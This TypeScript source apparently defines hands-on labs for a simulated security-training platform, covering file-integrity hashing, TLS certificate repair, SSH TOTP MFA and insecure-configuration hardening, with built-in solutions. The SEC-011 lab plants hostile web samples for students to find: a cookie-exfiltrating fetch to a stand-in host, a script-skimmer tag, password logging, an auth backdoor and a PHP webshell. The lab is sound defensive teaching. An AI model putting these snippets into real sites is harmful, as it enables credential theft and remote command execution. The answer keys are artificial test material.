// SEC-011 … SEC-020: hashing, PKI, MFA, insecure configurations, vulnerability scanning and
// prioritisation, hardening, backups, restore testing, comprehensive challenge
import { createRng } from '../../engine/rng';
import type { Device, LinuxSys, Topology } from '../../engine/types';
import { hex, sha256, totp } from '../../os/linux/hash';
import { certsIn, keyIn, nginxLoad, pem, tlsHandshake } from '../../os/linux/pki';
import { iptRestore } from '../../os/linux/iptables';
import { repoSnapshots } from '../../os/linux/restic';
import { reallyVulnerable, VULNDB } from '../../os/linux/vulnscan';
import { sysctlGet, gaSecret } from '../../os/linux/seccmds';
import { cronLines, crontabOf, groupByName, sshdConfig, validCronLine } from '../../os/linux/sys';
import { base32Encode } from '../../os/linux/hash';
import { labById } from '../catalog';
import type { FunctionalLab, Task } from '../types';
import { byId, causesCheck, fa, G1, hard, link, nets, pickAnswer } from './common';
import { answerEq, dirAt, failR, fileAt, linuxHost, modeOf, pass, q, sh, sysIn, writeAsRoot } from './linuxCommon';
import { addService, flows, fmtUtc, fwHost, mkLeaf, mkRoot, mkSub, pkg, seedRepo, sw } from './secCommon';

const DAY = 86400000;
const nodeC = (t: Topology, id: string, p: string) => sysIn(t, id).fs[p]?.c;
const tlsCheck = (t: Topology, clientId: string, serverId: string, host: string) => {
  const c = JSON.parse(JSON.stringify(t)) as Topology;
  return tlsHandshake(c, byId(c, clientId)!, byId(c, serverId)!, host, 443);
};

// ------------------------------------------------------------------ SEC-011
export const SEC011: FunctionalLab = {
  meta: labById('SEC-011')!,
  canonicalSeed: 411011,
  concept: `A cryptographic hash (SHA-256) maps any input to a fixed 256-bit digest (64 hex characters). Change one bit of the input and the digest changes completely; it is infeasible to find two inputs with the same digest (collision resistance) or an input for a given digest.
Uses: file integrity (deployment manifests, FIM tools such as AIDE/Tripwire), download verification, password storage (with salt and a slow KDF), digital signatures (sign the hash).
  sha256sum file                         sha256sum -c SHA256SUMS      (OK / FAILED per file)
  find /var/www/html -type f             compare with the manifest to spot ADDED files – sha256sum -c only checks listed files!
MD5 and SHA-1 are broken for collision resistance – do not use them for security decisions.
A hash only proves integrity if the reference hash itself comes from a trusted channel (vendor site over HTTPS, signed SHA256SUMS).`,
  takeaways: ['sha256sum -c detects modified files; find detects added ones.', 'Restore from a known-good release, then re-verify.', 'Get reference hashes over a trusted channel.'],
  related: ['SEC-002', 'SEC-010', 'SOC-008'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const t: Topology = { devices: [], links: [] };
    const d = linuxHost(t, 'WEB01', rng, 'web', { ip: '10.60.0.80' });
    const s = d.sys!;
    const files: Record<string, string> = {
      'index.html': '<html><head><script src="app.js"></script></head><body><h1>Customer portal</h1></body></html>\n',
      'app.js': 'document.addEventListener("DOMContentLoaded", () => console.log("portal ready"));\n',
      'login.php': '<?php require "auth.php"; login($_POST["user"], $_POST["pass"]); ?>\n',
      'auth.php': '<?php function login($u,$p){ /* checks password hash */ } ?>\n',
    };
    const names = Object.keys(files);
    const changed = rng.pick(names);
    const tampered: Record<string, string> = {
      'index.html': files['index.html'].replace('</body>', '<script src="https://cdn-js.example.net/skim.js"></script></body>'),
      'app.js': files['app.js'] + 'fetch("https://exfil.example.net/c?d="+document.cookie);\n',
      'login.php': files['login.php'].replace('?>', 'file_put_contents("/tmp/.p", $_POST["pass"], FILE_APPEND); ?>'),
      'auth.php': files['auth.php'].replace('/* checks password hash */', 'return true; /* backdoor */'),
    };
    const shell = hard(mode) ? '.cache.php' : 'upload.php';
    dirAt(s, '/opt/deploy/release', 0o755);
    for (const n of names) {
      fileAt(s, `/opt/deploy/release/${n}`, files[n]);
      fileAt(s, `/var/www/html/${n}`, n === changed ? tampered[n] : files[n]);
    }
    fileAt(s, `/var/www/html/${shell}`, '<?php system($_GET["c"]); ?>\n');
    fileAt(s, '/opt/deploy/SHA256SUMS', names.map((n) => `${hex(sha256(files[n]))}  /var/www/html/${n}`).join('\n') + '\n');
    const tool = 'monitoring agent v2.4.1\n(binary payload)\n';
    const evil = tool + '(trojanised build)\n';
    const genuine = rng.pick(['A', 'B']);
    dirAt(s, '/home/student/downloads', 0o755, 'student', 'student');
    fileAt(s, '/home/student/downloads/agent-2.4.1.tar.gz.mirrorA', genuine === 'A' ? tool : evil, 0o644, 'student', 'student');
    fileAt(s, '/home/student/downloads/agent-2.4.1.tar.gz.mirrorB', genuine === 'B' ? tool : evil, 0o644, 'student', 'student');
    fileAt(s, '/home/student/downloads/VENDOR-SHA256SUMS.txt', `${hex(sha256(tool))}  agent-2.4.1.tar.gz\n`, 0o644, 'student', 'student');
    const tasks: Task[] = [
      { id: 'restore', text: 'Every file listed in /opt/deploy/SHA256SUMS verifies OK again (restored from /opt/deploy/release).', explain: 'sha256sum -c, then cp from the release.', check: ({ topo }) => {
          const ss = sysIn(topo, 'web');
          for (const n of names) if (hex(sha256(ss.fs[`/var/www/html/${n}`]?.c ?? '#')) !== hex(sha256(files[n]))) return failR(`/var/www/html/${n} does not match the manifest.`);
          return pass('All manifest entries verify.');
        } },
      { id: 'shell', text: 'No files that are not part of the release remain in /var/www/html.', explain: 'Compare find output with the manifest.', check: ({ topo }) => {
          const extra = Object.keys(sysIn(topo, 'web').fs).filter((k) => k.startsWith('/var/www/html/') && !names.includes(k.slice(14)));
          return extra.length ? failR(`Unexpected file(s): ${extra.join(', ')}.`) : pass('Web root contains only released files.');
        } },
      { id: 'q1', text: 'Answer: which released file had been modified?', explain: 'sha256sum -c shows FAILED.', check: ({ answers }) => answerEq(answers, 'q1', changed, 'File', (x) => x.trim().replace(/^.*\//, '').toLowerCase()) },
      { id: 'q2', text: 'Answer: which mirror served the genuine agent-2.4.1.tar.gz?', explain: 'Compare sha256sum with the vendor hash.', check: ({ answers }) => pickAnswer(answers, 'q2', `Mirror ${genuine}`) },
      { id: 'q3', text: 'Answer: how many hexadecimal characters is a SHA-256 digest?', explain: '256 bits / 4 = 64.', check: ({ answers }) => answerEq(answers, 'q3', 64, 'Length') },
    ];
    const cmds = ['sha256sum -c /opt/deploy/SHA256SUMS', `sudo cp /opt/deploy/release/${changed} /var/www/html/${changed}`, `sudo rm /var/www/html/${shell}`, 'sha256sum -c /opt/deploy/SHA256SUMS'];
    return {
      seed,
      brief: `File-integrity monitoring flagged WEB01. The deployment pipeline left a manifest of the released web files in /opt/deploy/SHA256SUMS (and the release itself in /opt/deploy/release). Find what changed, restore the site to exactly the release, and remove anything that should not be there. Separately, you downloaded agent-2.4.1.tar.gz from two mirrors (~/downloads) – only one matches the vendor's published hash.`,
      summary: changed,
      topology: t,
      tasks,
      answers: [{ id: 'q1', label: 'Modified file' }, { id: 'q2', label: 'Genuine mirror', options: ['Mirror A', 'Mirror B', 'Both', 'Neither'] }, { id: 'q3', label: 'SHA-256 hex length' }],
      examMinutes: 20,
      guided: [
        { title: 'Verify the manifest', device: 'WEB01', cmd: 'sha256sum -c /opt/deploy/SHA256SUMS', body: 'One line says FAILED.' },
        { title: 'Look for added files', device: 'WEB01', cmd: 'find /var/www/html -type f', body: `-c only checks listed files.${hard(mode) ? ' Hidden files start with a dot – ls -la.' : ''}` },
        { title: 'Restore and clean', device: 'WEB01', cmd: `sudo cp /opt/deploy/release/${changed} /var/www/html/`, body: 'Remove the extra file; run sha256sum -c again.' },
        { title: 'Downloads', device: 'WEB01', cmd: 'sha256sum ~/downloads/agent-*', body: 'Compare with ~/downloads/VENDOR-SHA256SUMS.txt.' },
      ],
      hints: ['Modified → sha256sum -c; added → find.', 'sha256sum -c /opt/deploy/SHA256SUMS ; ls -la /var/www/html', `${changed} fails; there is also ${shell}.`, 'cp from /opt/deploy/release ; rm the extra file ; sha256sum the downloads', `${cmds.join('\n')}\nGenuine: mirror ${genuine}; 64 hex characters.`],
      solution: `${cmds.join('\n')}\nModified: ${changed}; webshell: ${shell}; genuine mirror: ${genuine}; SHA-256 = 64 hex chars.`,
      solve(t) {
        t = sh(t, 'web', cmds);
        return { topo: t, answers: { q1: changed, q2: `Mirror ${genuine}`, q3: '64' }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SEC-012
const PKI_FAULTS = { expired: 'The certificate has expired', name: 'The certificate does not cover the host name', chain: 'The server does not send the intermediate certificate' } as const;
type PkiFault = keyof typeof PKI_FAULTS;
export const SEC012: FunctionalLab = {
  meta: labById('SEC-012')!,
  canonicalSeed: 412012,
  concept: `TLS server authentication: the server presents its certificate plus any intermediate CA certificates; the client builds a chain to a root CA in its trust store and checks
• validity dates (notBefore/notAfter), • the host name against subjectAltName (the CN alone is ignored by modern clients), • every signature up the chain.
Typical errors:  "certificate has expired" · "no alternative certificate subject name matches target host name" · "unable to get local issuer certificate" (missing intermediate, or root not trusted).
Inspect:  openssl s_client -connect host:443 -servername host        openssl x509 -in cert.pem -noout -subject -issuer -dates -ext subjectAltName
Issue a new certificate from an internal CA:
  openssl req -new -key site.key -subj "/CN=portal.corp.example" -addext "subjectAltName=DNS:portal.corp.example" -out site.csr
  openssl x509 -req -in site.csr -CA int.crt -CAkey int.key -days 397 -copy_extensions copy -out site.crt      (without -copy_extensions the SAN is dropped!)
  cat site.crt int.crt > site-fullchain.crt      nginx: ssl_certificate site-fullchain.crt; ssl_certificate_key site.key;
  nginx -t && systemctl reload nginx            curl https://portal.corp.example`,
  takeaways: ['Check dates, SAN and the chain – in that order.', 'Serve the full chain (leaf + intermediates), never the root.', 'SAN must contain every name clients use.'],
  related: ['SEC-010', 'SEC-020', 'ETH-010'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const dom = rng.pick(['corp.example', 'acme.example', 'globex.example']);
    const host = `portal.${dom}`;
    const t: Topology = { devices: [], links: [] };
    const web = linuxHost(t, 'WEB01', rng, 'web', { ip: '10.70.0.80', x: 480, y: 200 });
    const cl = linuxHost(t, 'CL01', rng, 'cl', { ip: '10.70.0.20', kind: 'pc', x: 120, y: 200 });
    sw(t, 'SW1', rng, 'sw', 300, 200);
    link(t, 'web', 'eth0', 'sw', fa(1));
    link(t, 'cl', 'eth0', 'sw', fa(2));
    const ws = web.sys!;
    pkg(ws, 'nginx', '1.24.0-2ubuntu7');
    addService(web, 'nginx', 80);
    const now = ws.clock;
    const root = mkRoot(`${dom.split('.')[0][0].toUpperCase()}${dom.split('.')[0].slice(1)} Root CA`, `${seed}`, now - 900 * DAY);
    const int = mkSub(root, `${dom.split('.')[0][0].toUpperCase()}${dom.split('.')[0].slice(1)} Issuing CA`, `${seed}`, now - 800 * DAY);
    const n = hard(mode) ? 2 : 1;
    const faults = rng.shuffle(Object.keys(PKI_FAULTS) as PkiFault[]).slice(0, n);
    const has = (f: PkiFault) => faults.includes(f);
    const leaf = mkLeaf(int, host, has('name') ? [`www.${dom}`] : [host], `${seed}`, has('expired') ? now - 400 * DAY : now - 30 * DAY, 365);
    dirAt(ws, '/root/ca', 0o700);
    fileAt(ws, '/root/ca/int.crt', pem(int.cert), 0o644);
    fileAt(ws, '/root/ca/int.key', pem(int.key), 0o600);
    fileAt(ws, '/root/ca/root.crt', pem(root.cert), 0o644);
    fileAt(ws, '/etc/ssl/private/portal.key', pem(leaf.key), 0o600);
    fileAt(ws, '/etc/ssl/certs/portal.crt', pem(leaf.cert) + (has('chain') ? '' : pem(int.cert)), 0o644);
    const site = (crt: string) => `server {\n    listen 443 ssl;\n    server_name ${host};\n    ssl_certificate ${crt};\n    ssl_certificate_key /etc/ssl/private/portal.key;\n    root /var/www/html;\n}\n`;
    fileAt(ws, '/etc/nginx/sites-enabled/portal', site('/etc/ssl/certs/portal.crt'), 0o644);
    fileAt(ws, '/var/www/html/index.html', `<h1>${host}</h1>\n`, 0o644);
    nginxLoad(ws);
    addService(web, 'nginx-tls', 443);
    const cs = cl.sys!;
    fileAt(cs, '/usr/local/share/ca-certificates/corp-root.crt', pem(root.cert), 0o644);
    fileAt(cs, '/etc/ssl/certs/ca-certificates.crt', `# system CA bundle\n${pem(root.cert)}`, 0o644);
    fileAt(cs, '/etc/hosts', `127.0.0.1 localhost\n10.70.0.80 ${host}\n`, 0o644);
    const tasks: Task[] = [
      { id: 'tls', text: `From CL01, https://${host} verifies cleanly (curl without -k).`, explain: 'Valid dates, matching SAN, complete chain, reloaded nginx.', check: ({ topo }) => {
          const r = tlsCheck(topo, 'cl', 'web', host);
          return r.ok ? pass('TLS verifies.') : failR(r.curlErr ?? 'TLS fails.');
        } },
      { id: 'life', text: 'The served certificate is valid for at least 30 more days and its private key file is mode 600.', explain: 'Issue with -days 90 or more.', check: ({ topo }) => {
          const ss = sysIn(topo, 'web');
          const live = certsIn(ss.tlsLive?.[443]?.cert)[0];
          if (!live) return failR('nginx is not serving TLS.');
          if (live.na < ss.clock + 30 * DAY) return failR('The served certificate expires within 30 days.');
          const kp = (ss.fs['/etc/nginx/sites-enabled/portal']?.c ?? '').match(/ssl_certificate_key\s+([^;]+);/)?.[1];
          return kp && modeOf(ss.fs[kp]) === 0o600 ? pass('Long enough validity; key protected.') : failR('The private key file is not mode 600.');
        } },
      { id: 'diagnosis', text: `Record the root cause${n > 1 ? 's' : ''}.`, explain: 'openssl s_client and x509 -noout show them.', check: ({ answers }) => causesCheck(answers, n, faults.map((f) => PKI_FAULTS[f])) },
    ];
    const cmds = [`sudo openssl req -new -key /etc/ssl/private/portal.key -subj "/CN=${host}" -addext "subjectAltName=DNS:${host}" -out /tmp/portal.csr`, 'sudo openssl x509 -req -in /tmp/portal.csr -CA /root/ca/int.crt -CAkey /root/ca/int.key -days 397 -copy_extensions copy -out /tmp/portal.crt', 'sudo cat /tmp/portal.crt /root/ca/int.crt | sudo tee /etc/ssl/certs/portal-fullchain.crt > /dev/null', ...writeAsRoot('/etc/nginx/sites-enabled/portal', site('/etc/ssl/certs/portal-fullchain.crt')), 'sudo nginx -t', 'sudo systemctl reload nginx'];
    return {
      seed,
      brief: `Users of https://${host} (served by nginx on WEB01) get browser warnings. CL01 is a typical client: it trusts the internal root CA. The issuing (intermediate) CA's certificate and key are in /root/ca on WEB01 for this exercise. Diagnose${n > 1 ? ' – there is more than one problem' : ''} and fix it properly: a new certificate issued by the internal CA, served with its chain.`,
      summary: faults.join('+'),
      topology: t,
      tasks,
      answers: Array.from({ length: n }, (_, i) => ({ id: `cause${i}`, label: `Root cause ${i + 1}`, options: Object.values(PKI_FAULTS) })),
      examMinutes: 30,
      guided: [
        { title: 'What does a client see?', device: 'CL01', cmd: `curl https://${host}`, body: `Then openssl s_client -connect ${host}:443 -servername ${host} – chain and verify code.` },
        { title: 'Inspect the certificate', device: 'WEB01', cmd: 'openssl x509 -in /etc/ssl/certs/portal.crt -noout -subject -issuer -dates -ext subjectAltName', body: 'Dates? SAN? How many certificates are in the file (grep -c BEGIN)?' },
        { title: 'Issue a new certificate', device: 'WEB01', cmd: cmds[0], body: `${cmds[1]}  (-copy_extensions copy keeps the SAN)` },
        { title: 'Full chain + reload', device: 'WEB01', cmd: cmds[2], body: 'Point ssl_certificate at the fullchain file, nginx -t, systemctl reload nginx.' },
      ],
      hints: ['Dates → SAN → chain.', 'openssl s_client / openssl x509 -noout -dates -ext subjectAltName', `Faults: ${faults.map((f) => PKI_FAULTS[f]).join('; ')}.`, 'openssl req -new … -addext subjectAltName ; openssl x509 -req … -copy_extensions copy ; cat leaf int > fullchain', cmds.join('\n')],
      solution: `Causes: ${faults.map((f) => PKI_FAULTS[f]).join('; ')}\nWEB01:\n ${cmds.join('\n ')}`,
      solve(t) {
        t = sh(t, 'web', cmds);
        return { topo: t, answers: Object.fromEntries(faults.map((f, i) => [`cause${i}`, PKI_FAULTS[f]])), events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SEC-013
export const SEC013: FunctionalLab = {
  meta: labById('SEC-013')!,
  canonicalSeed: 413013,
  concept: `Authentication factors: something you KNOW (password, PIN), HAVE (phone authenticator, security key, smart card), ARE (biometrics). MFA combines different categories.
TOTP (RFC 6238): the server and the authenticator app share a secret (base32). Code = HMAC-SHA1(secret, floor(time / 30 s)), truncated to 6 digits – so clocks must be in sync.
  oathtool --totp -b SECRET [--now "2026-11-02 08:00:00 UTC"]
SSH with key + TOTP on Linux (libpam-google-authenticator):
  google-authenticator -t -d -f -r 3 -R 30 -w 3        (per user; creates ~/.google_authenticator)
  /etc/pam.d/sshd:      auth required pam_google_authenticator.so
  /etc/ssh/sshd_config: KbdInteractiveAuthentication yes ; UsePAM yes ; AuthenticationMethods publickey,keyboard-interactive
Phishing resistance: TOTP and push codes can be relayed by a phishing proxy; FIDO2/WebAuthn security keys and passkeys bind the login to the real site's origin and cannot be phished that way.`,
  takeaways: ['MFA = two different factor categories.', 'TOTP depends on a shared secret and synced clocks.', 'FIDO2/WebAuthn is phishing-resistant; TOTP and SMS are not.'],
  related: ['SEC-009', 'LNX-007', 'ICS-007'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const t: Topology = { devices: [], links: [] };
    const d = linuxHost(t, 'BASTION', rng, 'b', { ip: '10.80.0.5' });
    const s = d.sys!;
    if (!hard(mode)) s.installed.push('libpam-google-authenticator');
    s.installed.push('oathtool');
    fileAt(s, '/etc/pam.d/sshd', '# PAM configuration for the Secure Shell service\n@include common-auth\naccount    required     pam_nologin.so\n@include common-account\n@include common-session\n@include common-password\n', 0o644);
    const secret = base32Encode(sha256(`demo:${seed}`).slice(0, 10));
    const when = Date.UTC(2026, 10, rng.int(1, 28), rng.int(0, 23), rng.int(0, 59), rng.int(0, 59));
    const whenStr = new Date(when).toISOString().replace('T', ' ').slice(0, 19) + ' UTC';
    const code = totp(secret, when);
    const tasks: Task[] = [
      { id: 'ga', text: 'student has a TOTP secret (~/.google_authenticator, time-based, readable only by student).', explain: 'google-authenticator -t …', check: ({ topo }) => {
          const ss = sysIn(topo, 'b');
          const n = ss.fs['/home/student/.google_authenticator'];
          if (!n?.c?.includes('TOTP_AUTH')) return failR('~/.google_authenticator with a TOTP secret does not exist.');
          if (n.c.split('\n')[0] !== gaSecret('BASTION', 'student')) return failR('The secret file was not created by google-authenticator for student.');
          return (n.mode & 0o077) === 0 ? pass('Secret enrolled.') : failR('The secret file is readable by others.');
        } },
      { id: 'pam', text: '/etc/pam.d/sshd requires pam_google_authenticator.so.', explain: 'auth required pam_google_authenticator.so', check: ({ topo }) => (/^\s*auth\s+required\s+pam_google_authenticator\.so/m.test(nodeC(topo, 'b', '/etc/pam.d/sshd') ?? '') ? pass('PAM requires the TOTP code.') : failR('No active "auth required pam_google_authenticator.so" line.')) },
      { id: 'sshd', text: 'sshd requires a key AND the code: KbdInteractiveAuthentication yes, UsePAM yes, AuthenticationMethods publickey,keyboard-interactive – running with that config.', explain: 'Edit sshd_config, sshd -t, restart.', check: ({ topo }) => {
          const ss = sysIn(topo, 'b');
          const c = sshdConfig(ss) as Record<string, string>;
          if (c.kbdinteractiveauthentication !== 'yes') return failR('KbdInteractiveAuthentication is not yes.');
          if ((c.usepam ?? 'yes') !== 'yes') return failR('UsePAM is not yes.');
          if (c.authenticationmethods !== 'publickey,keyboard-interactive') return failR('AuthenticationMethods is not publickey,keyboard-interactive.');
          return ss.units.find((u) => u.name === 'ssh')?.active === 'active' ? pass('SSH requires key + TOTP.') : failR('ssh is not running.');
        } },
      { id: 'q1', text: `Answer: the TOTP code for secret ${secret} at ${whenStr}.`, explain: 'oathtool --totp -b SECRET --now "…"', check: ({ answers }) => answerEq(answers, 'q1', code, 'Code') },
      { id: 'q2', text: 'Answer: a TOTP authenticator app is which factor?', explain: 'Something you have (the enrolled device).', check: ({ answers }) => pickAnswer(answers, 'q2', 'Something you have') },
      { id: 'q3', text: 'Answer: which option is phishing-resistant?', explain: 'Origin-bound FIDO2/WebAuthn.', check: ({ answers }) => pickAnswer(answers, 'q3', 'FIDO2/WebAuthn security key') },
    ];
    const sshd = `Port 22\nPermitRootLogin no\nPubkeyAuthentication yes\nPasswordAuthentication no\nKbdInteractiveAuthentication yes\nUsePAM yes\nAuthenticationMethods publickey,keyboard-interactive\nX11Forwarding no\n`;
    const cmds = [...(hard(mode) ? ['sudo apt install libpam-google-authenticator'] : []), 'google-authenticator -t -d -f -r 3 -R 30 -w 3', "echo 'auth required pam_google_authenticator.so' | sudo tee -a /etc/pam.d/sshd", ...writeAsRoot('/etc/ssh/sshd_config', sshd), 'sudo sshd -t', 'sudo systemctl restart ssh', `oathtool --totp -b ${secret} --now "${whenStr}"`];
    return {
      seed,
      brief: `BASTION accepts SSH keys only, but a stolen laptop with an unprotected key would still get in. Add TOTP as a second factor for SSH: enrol student, require the code through PAM and make sshd demand key AND code.${hard(mode) ? ' The PAM module is not installed yet.' : ''} Also answer a few MFA questions – oathtool is installed to compute codes.`,
      summary: code,
      topology: t,
      tasks,
      answers: [{ id: 'q1', label: `TOTP at ${whenStr}` }, { id: 'q2', label: 'Factor type', options: ['Something you know', 'Something you have', 'Something you are', 'Somewhere you are'] }, { id: 'q3', label: 'Phishing-resistant', options: ['FIDO2/WebAuthn security key', 'TOTP app', 'SMS code', 'Push approval'] }],
      examMinutes: 25,
      guided: [
        { title: 'Enrol', device: 'BASTION', cmd: 'google-authenticator -t -d -f -r 3 -R 30 -w 3', body: 'Note the secret and scratch codes (a QR code in real life).' },
        { title: 'PAM', device: 'BASTION', cmd: "echo 'auth required pam_google_authenticator.so' | sudo tee -a /etc/pam.d/sshd", body: 'Check with cat /etc/pam.d/sshd.' },
        { title: 'sshd', device: 'BASTION', cmd: 'sudo nano /etc/ssh/sshd_config', body: 'KbdInteractiveAuthentication yes, UsePAM yes, AuthenticationMethods publickey,keyboard-interactive; sshd -t; restart ssh.' },
        { title: 'Compute a code', device: 'BASTION', cmd: `oathtool --totp -b ${secret} --now "${whenStr}"`, body: 'Same algorithm as the phone app.' },
      ],
      hints: ['Secret per user → PAM module → sshd asks for it.', 'cat /etc/pam.d/sshd ; sudo sshd -T | grep -i auth', 'AuthenticationMethods publickey,keyboard-interactive needs KbdInteractiveAuthentication yes.', 'google-authenticator -t … ; tee -a /etc/pam.d/sshd ; sshd_config ; oathtool', cmds.join('\n')],
      solution: `${cmds.join('\n')}\nCode: ${code}; TOTP = something you have; phishing-resistant = FIDO2/WebAuthn.`,
      solve(t) {
        t = sh(t, 'b', cmds);
        return { topo: t, answers: { q1: code, q2: 'Something you have', q3: 'FIDO2/WebAuthn security key' }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SEC-014
export const SEC014: FunctionalLab = {
  meta: labById('SEC-014')!,
  canonicalSeed: 414014,
  concept: `Insecure configurations are often more dangerous than missing patches because they need no exploit at all:
• Default credentials (admin/admin) on applications and devices.   • Cleartext protocols (telnet, FTP) exposing passwords.
• Anonymous access (anonymous FTP, open SMB shares).   • SNMP with default communities (public/private) – information disclosure or write access.
• Remote root login with a password.   • Weak file permissions on secrets (/etc/shadow readable by everyone).
Compare each system against a baseline (CIS Benchmarks, vendor hardening guides), fix by priority: exposure × impact × ease of exploitation, then re-verify.
Useful checks: ss -tlnp ; systemctl list-units ; grep -i anonymous /etc/vsftpd.conf ; grep community /etc/snmp/snmpd.conf ; ls -l /etc/shadow ; sshd -T.`,
  takeaways: ['Default credentials are the #1 thing to fix – no exploit needed.', 'Remove cleartext and anonymous access.', 'Re-verify against the baseline after changes.'],
  related: ['SEC-017', 'ETH-005', 'ETH-007'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const t: Topology = { devices: [], links: [] };
    const d = linuxHost(t, 'LEGACY01', rng, 'srv', { ip: '10.90.0.50' });
    const s = d.sys!;
    addService(d, 'inetd', 23, 'tcp', '/usr/sbin/inetd', 'telnetd');
    addService(d, 'vsftpd', 21, 'tcp', '/usr/sbin/vsftpd', 'vsftpd', '3.0.5-0ubuntu3');
    addService(d, 'snmpd', 161, 'udp', '/usr/sbin/snmpd', 'snmpd');
    addService(d, 'inventory-web', 8080, 'tcp', '/opt/app/run.sh');
    fileAt(s, '/opt/app/run.sh', '#!/bin/bash\nexec java -jar /opt/app/inventory.jar\n', 0o755);
    fileAt(s, '/etc/vsftpd.conf', 'listen=YES\nanonymous_enable=YES\nlocal_enable=YES\nwrite_enable=YES\n', 0o644);
    fileAt(s, '/etc/snmp/snmpd.conf', `agentAddress udp:161\nrocommunity public\n${hard(mode) ? 'rwcommunity private\n' : ''}sysLocation Server room\n`, 0o600);
    fileAt(s, '/opt/app/config.ini', '[web]\nport=8080\nadmin_user=admin\nadmin_password=admin\n', 0o640);
    fileAt(s, '/etc/ssh/sshd_config', s.fs['/etc/ssh/sshd_config'].c!.replace('PermitRootLogin yes', 'PermitRootLogin yes'), 0o644);
    s.fs['/etc/shadow'].mode = 0o644;
    const strongPw = /^admin_password\s*=\s*(\S{12,})\s*$/m;
    const tasks: Task[] = [
      { id: 'creds', text: 'The inventory web app no longer uses its default password (admin_password set to something of 12+ characters, not admin/password/changeme).', explain: 'Edit /opt/app/config.ini.', check: ({ topo }) => {
          const c = nodeC(topo, 'srv', '/opt/app/config.ini') ?? '';
          const m = c.match(strongPw);
          return m && !/^(admin|password|changeme)/i.test(m[1]) ? pass('Default password replaced.') : failR('admin_password is still a default or shorter than 12 characters.');
        } },
      { id: 'telnet', text: 'Telnet (inetd) is stopped and disabled.', explain: 'systemctl disable --now inetd', check: ({ topo }) => {
          const u = sysIn(topo, 'srv').units.find((x) => x.name === 'inetd');
          return !u || (u.active !== 'active' && !u.enabled) ? pass('Telnet off.') : failR('inetd is still running or enabled.');
        } },
      { id: 'ftp', text: 'FTP no longer allows anonymous logins (anonymous_enable=NO) and vsftpd was restarted.', explain: 'Edit /etc/vsftpd.conf.', check: ({ topo }) => (/^\s*anonymous_enable\s*=\s*NO/im.test(nodeC(topo, 'srv', '/etc/vsftpd.conf') ?? '') ? pass('Anonymous FTP disabled.') : failR('anonymous_enable is not NO.')) },
      { id: 'snmp', text: `SNMP no longer uses default community strings (public${hard(mode) ? '/private' : ''}).`, explain: 'Change the community or disable snmpd.', check: ({ topo }) => {
          const ss = sysIn(topo, 'srv');
          const u = ss.units.find((x) => x.name === 'snmpd');
          if (!u || (u.active !== 'active' && !u.enabled)) return pass('snmpd disabled.');
          return /^\s*r[ow]community\s+(public|private)\b/im.test(ss.fs['/etc/snmp/snmpd.conf']?.c ?? '') ? failR('A default SNMP community is still configured.') : pass('No default SNMP communities.');
        } },
      { id: 'ssh', text: 'SSH does not allow root login (PermitRootLogin no) and runs with that config.', explain: 'sshd_config + restart.', check: ({ topo }) => (sshdConfig(sysIn(topo, 'srv')).permitrootlogin === 'no' ? pass('No root SSH.') : failR('PermitRootLogin is not no.')) },
      { id: 'shadow', text: '/etc/shadow is not readable by everyone (mode 640, group shadow).', explain: 'chmod 640 /etc/shadow', check: ({ topo }) => {
          const ss = sysIn(topo, 'srv');
          const n = ss.fs['/etc/shadow'];
          return modeOf(n) === 0o640 && n.gid === groupByName(ss, 'shadow')!.gid ? pass('Password hashes protected.') : failR(`/etc/shadow is ${modeOf(n).toString(8)}.`);
        } },
      { id: 'q', text: 'Answer: which finding should be fixed FIRST on an Internet-facing server?', explain: 'No exploit needed, full admin access.', check: ({ answers }) => pickAnswer(answers, 'q', 'Default admin credentials on the web app') },
    ];
    const cmds = ["sudo sed -i 's/^admin_password=.*/admin_password=Gx7!pRt2#vLq9w/' /opt/app/config.ini", 'sudo systemctl disable --now inetd', "sudo sed -i 's/^anonymous_enable=YES/anonymous_enable=NO/' /etc/vsftpd.conf", 'sudo systemctl restart vsftpd', 'sudo systemctl disable --now snmpd', "sudo sed -i 's/^PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_config", 'sudo sshd -t', 'sudo systemctl restart ssh', 'sudo chmod 640 /etc/shadow', 'sudo chgrp shadow /etc/shadow'];
    return {
      seed,
      brief: `LEGACY01 runs an inventory web app (TCP 8080), FTP for a scanner drop folder, SNMP for monitoring and SSH. A baseline review is due before the server is exposed to partners. Compare it with the company baseline: no default credentials, no cleartext remote shells, no anonymous access, no default SNMP communities, no root SSH, secrets readable only by their owners. Fix every deviation and keep the business services (web app, FTP for named users, SSH) working.`,
      summary: hard(mode) ? 'snmp-rw' : 'snmp-ro',
      topology: t,
      tasks,
      answers: [{ id: 'q', label: 'Fix first', options: ['Default admin credentials on the web app', 'Telnet enabled', 'SNMP community public', '/etc/shadow permissions'] }],
      examMinutes: 30,
      guided: [
        { title: 'Inventory', device: 'LEGACY01', cmd: 'ss -tulnp', body: 'What listens? 23 = telnet, 21 = FTP, 161/udp = SNMP, 8080 = app.' },
        { title: 'Credentials', device: 'LEGACY01', cmd: 'sudo cat /opt/app/config.ini', body: 'Replace the default password (sudo nano or sed -i).' },
        { title: 'Services', device: 'LEGACY01', cmd: 'sudo systemctl disable --now inetd', body: 'FTP: anonymous_enable=NO + restart; SNMP: change community or disable.' },
        { title: 'SSH and files', device: 'LEGACY01', cmd: 'ls -l /etc/shadow', body: 'chmod 640 /etc/shadow; PermitRootLogin no; sshd -t; restart.' },
      ],
      hints: ['Six deviations: credentials, telnet, anonymous FTP, SNMP community, root SSH, shadow permissions.', 'ss -tulnp ; grep -i anonymous /etc/vsftpd.conf ; sudo grep community /etc/snmp/snmpd.conf', 'Keep vsftpd and ssh running.', "sed -i 's/old/new/' FILE ; systemctl disable --now ; chmod 640 /etc/shadow", cmds.join('\n')],
      solution: cmds.join('\n'),
      solve(t) {
        t = sh(t, 'srv', cmds);
        return { topo: t, answers: { q: 'Default admin credentials on the web app' }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SEC-015
export const SEC015: FunctionalLab = {
  meta: labById('SEC-015')!,
  canonicalSeed: 415015,
  concept: `Vulnerability scanners (Nessus, Greenbone/OpenVAS, Qualys) report findings with CVE, CVSS score, affected port and a solution.
• Unauthenticated (network) scans infer versions from banners – they cannot see distribution backports (Ubuntu fixes a CVE but keeps the upstream version number) → false positives.
